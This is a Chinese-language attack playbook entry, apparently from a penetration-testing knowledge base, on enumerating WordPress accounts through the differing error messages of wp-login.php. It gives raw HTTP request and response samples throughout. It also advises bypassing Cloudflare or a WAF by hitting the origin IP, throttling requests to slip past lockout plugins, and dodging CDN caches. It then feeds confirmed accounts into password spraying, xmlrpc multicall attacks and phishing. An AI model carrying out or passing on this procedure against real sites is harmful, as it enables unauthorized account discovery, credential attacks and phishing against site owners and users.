# WordPress wp-login.php 登录报错文案差分 → 账号（邮箱）枚举

## 原理
WordPress 核心 `wp-login.php` 的错误文案由 `wp_authenticate()` 的错误码分流：

| 条件 | 错误码 | 页面文案 |
|---|---|---|
| 用户名/邮箱不存在 | `invalid_username` | `Error: The username <X> is not registered on this site. If you are unsure of your username, try your email address instead.` |
| 邮箱未注册 | `invalid_email` | `Error: Unknown email address. Check again or try your username.` |
| 账号存在、口令错误 | `incorrect_password` | `Error: The password you entered for the email address/username <X> is incorrect. Lost your password?` |

三态文案不同 ⇒ 匿名可判定账号存在性。同时 `incorrect_password` 的文案会回显**命中的登录标识**，因此当 `log` 传邮箱而返回 `for the email address ...` 时，可确认该站允许邮箱登录、登录名即邮箱。

## 前置条件
1. 目标运行标准 WordPress，`/wp-login.php` 直接可达（未被 hide-login 插件改名、未整站 403）。
2. **必须先 GET 一次登录页**并保存 cookie（`wordpress_test_cookie=WP Cookie check`），否则 POST 返回 `Error: Cookies are blocked or not supported by your browser.`，会掩盖真实 oracle。
3. 若前置 Cloudflare/WAF，优先 `--resolve` 直连源站 IP（本靶标源站可直连）；直连时 Host/SNI 仍写业务域名。
4. 该站未通过 `login_errors` 过滤器统一文案（WordPress 6.x 默认仍泄露；部分安全插件会泛化为 "Unknown username or incorrect password"）。

## 请求样例

### 1) 取 testcookie
```http
GET /wp-login.php HTTP/1.1
Host: <target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Connection: close

```
响应 200，标准登录表单 `loginform / log / pwd / testcookie`，`Set-Cookie: wordpress_test_cookie=WP Cookie check`。

### 2) 阳性：账号存在
```http
POST /wp-login.php HTTP/1.1
Host: <target>
Cookie: wordpress_test_cookie=WP%20Cookie%20check
Content-Type: application/x-www-form-urlencoded

log=<user>@<domain>&pwd=WrongPass123!&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1
```
→ `200`，`<div id="login_error">Error: The password you entered for the email address <user>@<domain> is incorrect. Lost your password?</div>`

### 3) 阴性：用户名不存在
```http
POST /wp-login.php HTTP/1.1
Host: <target>
Cookie: wordpress_test_cookie=WP%20Cookie%20check
Content-Type: application/x-www-form-urlencoded

log=<user>&pwd=WrongPass123!&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1
```
→ `200`，`login_error = The username <user> is not registered on this site...`

### 4) 阴性：邮箱不存在
`log=zz_nosuch_<ts>@example.invalid` → `Unknown email address. Check again or try your username.`

## 判据
- 只改 `log`，其余全同；三次文案互不相同即为 oracle 成立。
- `incorrect_password` = **命中有效登录名**（可直接进口令喷洒名单）。
- 回显中出现 `for the email address` ⇒ 登录名是完整邮箱，后续喷洒/钓鱼直接用邮箱而非 slug。

## 常与哪条链配合
1. `GET /wp-json/wp/v2/users?per_page=100`（未授权可读时）拿 `name`/`slug` → 按 `<slug>@<domain>`、`<first>.<last>@<domain>` 组合候选邮箱 → 用本 oracle 判定。
2. 判定出的账号送 `xmlrpc.php system.multicall`（kb 177）或 `/wp-login.php` 低速率喷洒；注意本 oracle 与喷洒共用同一 login lockout 计数器。
3. `?author=1..N` 或 `/wp-json/wp/v2/users/<id>`（kb 1055）可交叉验证 ID 与显示名。

## 失败/误判常见原因
- **没带 testcookie**：全部 POST 都回 `Cookies are blocked`，看起来像"都一样"，实为前置没做对。
- **安全插件泛化文案**：三态同文，通道作废，改走 REST/xmlrpc/忘记密码接口。
- **Hide My WP / 改登录路径**：`/wp-login.php` 404/302 到首页，先指纹找真实登录入口。
- **登录锁定插件**（Limit Login Attempts 类）：连续错误后回 `Too many failed login attempts`，与账号存在性无关，别误判为"账号不存在"。控制节奏 ≥1s/请求，先做 2~3 条基线再加量。
- **缓存/CDN 边缘**：同一 URL 被缓存会返回上一次响应，加随机 query 或改 `log` 值即可避开。
- **仅 slug 可用**：个别站点禁用邮箱登录，传邮箱会回 "not registered"，但传 slug 命中 —— 两种形式都要试。
